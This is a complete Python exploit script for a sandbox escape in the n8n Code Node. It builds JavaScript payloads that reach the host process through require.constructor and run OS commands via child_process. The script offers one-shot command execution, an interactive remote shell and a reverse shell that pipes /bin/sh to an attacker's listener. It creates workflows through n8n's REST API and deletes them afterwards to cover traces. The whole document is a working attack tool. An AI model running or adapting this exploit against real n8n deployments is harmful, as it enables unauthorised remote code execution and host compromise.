#!/usr/bin/env python3
"""
n8n VM Sandbox Escape → Remote Code Execution
==============================================
Escapes the node:vm sandbox via host-realm .constructor traversal.
Any authenticated user with Code Node access can execute OS commands
on the task runner host.

Usage:
  python3 exploit.py --url https://target.com -e user@mail.com -p pass --cmd 'id'
  python3 exploit.py --url https://target.com -e user@mail.com -p pass --interactive
  python3 exploit.py --url https://target.com -e user@mail.com -p pass --reverse-shell --lhost IP --lport 4444
"""

import argparse
import json
import sys
import textwrap
import time

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    print("[!] pip install requests", file=sys.stderr)
    sys.exit(1)

BANNER = r"""
  ███╗   ██╗ █████╗ ███╗   ██╗    ██████╗  ██████╗███████╗
  ████╗  ██║██╔══██╗████╗  ██║    ██╔══██╗██╔════╝██╔════╝
  ██╔██╗ ██║╚█████╔╝██╔██╗ ██║    ██████╔╝██║     █████╗
  ██║╚██╗██║██╔══██╗██║╚██╗██║    ██╔══██╗██║     ██╔══╝
  ██║ ╚████║╚█████╔╝██║ ╚████║    ██║  ██║╚██████╗███████╗
  ╚═╝  ╚═══╝ ╚════╝ ╚═╝  ╚═══╝    ╚═╝  ╚═╝ ╚═════╝╚══════╝
  n8n Code Node VM Sandbox Escape → RCE
"""


def build_rce_payload(cmd):
    return textwrap.dedent(f"""\
        const HostFunction = require.constructor;
        const proc = HostFunction('return process')();
        const cp = proc.mainModule.require('child_process');
        const result = cp.execSync({json.dumps(cmd)}, {{
            encoding: 'utf-8',
            timeout: 10000,
            stdio: ['pipe', 'pipe', 'pipe']
        }});
        return [{{json: {{
            vulnerability: 'n8n VM Sandbox Escape',
            version: proc.version || 'unknown',
            command: {json.dumps(cmd)},
            output: result.trim(),
            pid: proc.pid,
            cwd: proc.cwd(),
            uid: proc.getuid ? proc.getuid() : 'N/A',
            platform: proc.platform,
            arch: proc.arch
        }}}}];
    """)


def build_revshell_payload(lhost, lport):
    return textwrap.dedent(f"""\
        const proc = require.constructor('return process')();
        const net = proc.mainModule.require('net');
        const cp = proc.mainModule.require('child_process');
        await new Promise((resolve, reject) => {{
            const c = net.connect({lport}, '{lhost}', () => {{
                const sh = cp.spawn('/bin/sh', []);
                c.pipe(sh.stdin);
                sh.stdout.pipe(c);
                sh.stderr.pipe(c);
                sh.on('exit', () => {{ c.end(); resolve(); }});
            }});
            c.on('error', e => reject(new Error('Connect failed: ' + e.message)));
        }});
        await new Promise(r => setTimeout(r, 300000));
        return [{{json: {{status: 'shell_closed'}}}}];
    """)


class N8nExploit:
    def __init__(self, base_url, timeout=30):
        self.base_url = base_url.rstrip('/')
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers.update({'Content-Type': 'application/json'})
        self.timeout = timeout

    def check_target(self):
        try:
            r = self.s.get(f'{self.base_url}/healthz', timeout=self.timeout)
            return r.status_code == 200
        except requests.ConnectionError:
            return False

    def authenticate(self, email, password):
        r = self.s.post(
            f'{self.base_url}/rest/login',
            json={'emailOrLdapLoginId': email, 'password': password},
            timeout=self.timeout
        )
        if r.status_code == 200:
            c = self.s.cookies.get('n8n-auth')
            if c:
                self.s.headers['Cookie'] = f'n8n-auth={c}'
            return bool(r.json().get('data', {}).get('id'))
        return False

    def create_workflow(self, code, name='PoC-RCE'):
        wf = {
            'name': name,
            'nodes': [
                {
                    'parameters': {},
                    'name': 'Manual Trigger',
                    'type': 'n8n-nodes-base.manualTrigger',
                    'typeVersion': 1,
                    'position': [250, 300],
                },
                {
                    'parameters': {'jsCode': code},
                    'name': 'RCE',
                    'type': 'n8n-nodes-base.code',
                    'typeVersion': 2,
                    'position': [470, 300],
                },
            ],
            'connections': {
                'Manual Trigger': {
                    'main': [[{'node': 'RCE', 'type': 'main', 'index': 0}]]
                }
            },
            'settings': {'executionOrder': 'v1'},
        }
        r = self.s.post(f'{self.base_url}/rest/workflows', json=wf, timeout=self.timeout)
        if r.status_code in (200, 201):
            resp = r.json()
            return resp.get('data', resp).get('id') or resp.get('id')
        print(f'[!] Create workflow failed: {r.status_code}', file=sys.stderr)
        return None

    def execute(self, wf_id):
        r = self.s.post(
            f'{self.base_url}/rest/workflows/{wf_id}/run',
            json={'triggerToStartFrom': {'name': 'Manual Trigger'}},
            timeout=self.timeout
        )
        if r.status_code != 200:
            print(f'[!] Execute failed: {r.status_code}', file=sys.stderr)
            return None
        exec_id = r.json().get('data', {}).get('executionId')
        if not exec_id:
            return None
        return self._poll(exec_id)

    def _poll(self, exec_id, wait=30):
        for _ in range(wait):
            time.sleep(1)
            r = self.s.get(f'{self.base_url}/rest/executions/{exec_id}', timeout=self.timeout)
            if r.status_code != 200:
                continue
            ex = r.json().get('data', r.json())
            if ex.get('status') == 'success':
                return self._extract(ex)
            elif ex.get('status') in ('error', 'crashed'):
                raw = str(ex.get('data', ''))
                if 'Code generation from strings disallowed' in raw:
                    print('[!] Target has --disallow-code-generation-from-strings (internal mode)', file=sys.stderr)
                    print('[!] This exploit works against EXTERNAL runners only', file=sys.stderr)
                else:
                    print(f'[!] Execution failed', file=sys.stderr)
                return None
        return None

    def _extract(self, execution):
        raw = execution.get('data', '')
        if isinstance(raw, dict):
            raw = json.dumps(raw)
        try:
            arr = json.loads(raw) if isinstance(raw, str) else []
        except (json.JSONDecodeError, ValueError):
            return None
        if isinstance(arr, list):
            for entry in arr:
                if isinstance(entry, dict) and 'vulnerability' in entry:
                    result = {}
                    for k, v in entry.items():
                        if isinstance(v, str) and v.isdigit() and 0 <= int(v) < len(arr):
                            result[k] = arr[int(v)]
                        else:
                            result[k] = v
                    return result
        return None

    def cleanup(self, wf_id):
        self.s.delete(f'{self.base_url}/rest/workflows/{wf_id}', timeout=self.timeout)


def main():
    parser = argparse.ArgumentParser(
        description='n8n VM Sandbox Escape → RCE',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    parser.add_argument('--url', required=True, help='Target n8n URL')
    parser.add_argument('-e', '--email', required=True, help='User email')
    parser.add_argument('-p', '--password', required=True, help='User password')
    parser.add_argument('--cmd', help='Command to execute')
    parser.add_argument('--interactive', action='store_true', help='Interactive shell')
    parser.add_argument('--reverse-shell', action='store_true', help='Reverse shell')
    parser.add_argument('--lhost', default='127.0.0.1', help='Listener IP')
    parser.add_argument('--lport', type=int, default=4444, help='Listener port')
    parser.add_argument('--no-cleanup', dest='cleanup', action='store_false', default=True)
    parser.add_argument('-q', '--quiet', action='store_true')
    args = parser.parse_args()

    if not args.cmd and not args.interactive and not args.reverse_shell:
        parser.error('Specify --cmd, --interactive, or --reverse-shell')

    if not args.quiet:
        print(BANNER)

    exploit = N8nExploit(args.url)

    print(f'[*] Target: {args.url}')
    if not exploit.check_target():
        print('[!] Target not reachable', file=sys.stderr)
        sys.exit(1)
    print('[+] Target is up')

    print(f'[*] Authenticating...')
    if not exploit.authenticate(args.email, args.password):
        print('[!] Authentication failed', file=sys.stderr)
        sys.exit(1)
    print('[+] Authenticated')

    if args.reverse_shell:
        print(f'[*] Sending reverse shell → {args.lhost}:{args.lport}')
        print(f'[*] Make sure your listener is running: nc -lvnp {args.lport}')
        time.sleep(2)
        code = build_revshell_payload(args.lhost, args.lport)
        wf_id = exploit.create_workflow(code, 'PoC-RevShell')
        if wf_id:
            exploit.s.post(
                f'{exploit.base_url}/rest/workflows/{wf_id}/run',
                json={'triggerToStartFrom': {'name': 'Manual Trigger'}},
                timeout=exploit.timeout
            )
            print(f'[+] Reverse shell fired → check your listener')
            if args.cleanup:
                print(f'[*] Cleanup: DELETE {exploit.base_url}/rest/workflows/{wf_id}')

    elif args.interactive:
        print('[*] Interactive mode — type "exit" to quit\n')
        while True:
            try:
                cmd = input('n8n-rce> ').strip()
            except (EOFError, KeyboardInterrupt):
                print('\n[*] Exit')
                break
            if not cmd or cmd.lower() in ('exit', 'quit'):
                break
            code = build_rce_payload(cmd)
            wf_id = exploit.create_workflow(code, f'PoC-{int(time.time())}')
            if not wf_id:
                continue
            result = exploit.execute(wf_id)
            exploit.cleanup(wf_id)
            if result:
                print(result.get('output', '(no output)'))
            else:
                print('[!] Failed')

    else:
        print(f'[*] Executing: {args.cmd}')
        code = build_rce_payload(args.cmd)
        wf_id = exploit.create_workflow(code)
        if not wf_id:
            sys.exit(1)
        print(f'[+] Workflow: {wf_id}')
        result = exploit.execute(wf_id)
        if args.cleanup:
            exploit.cleanup(wf_id)
        if result:
            print(f'\n{"="*60}')
            print(f'  RCE SUCCESS — VM SANDBOX ESCAPED')
            print(f'{"="*60}')
            print(f'  Command:   {result.get("command")}')
            print(f'  Output:    {result.get("output")}')
            print(f'  PID:       {result.get("pid")}')
            print(f'  UID:       {result.get("uid")}')
            print(f'  Platform:  {result.get("platform")} / {result.get("arch")}')
            print(f'  Node:      {result.get("version")}')
            print(f'  CWD:       {result.get("cwd")}')
            print(f'{"="*60}')
        else:
            print('[!] Exploit failed', file=sys.stderr)
            sys.exit(1)


if __name__ == '__main__':
    main()
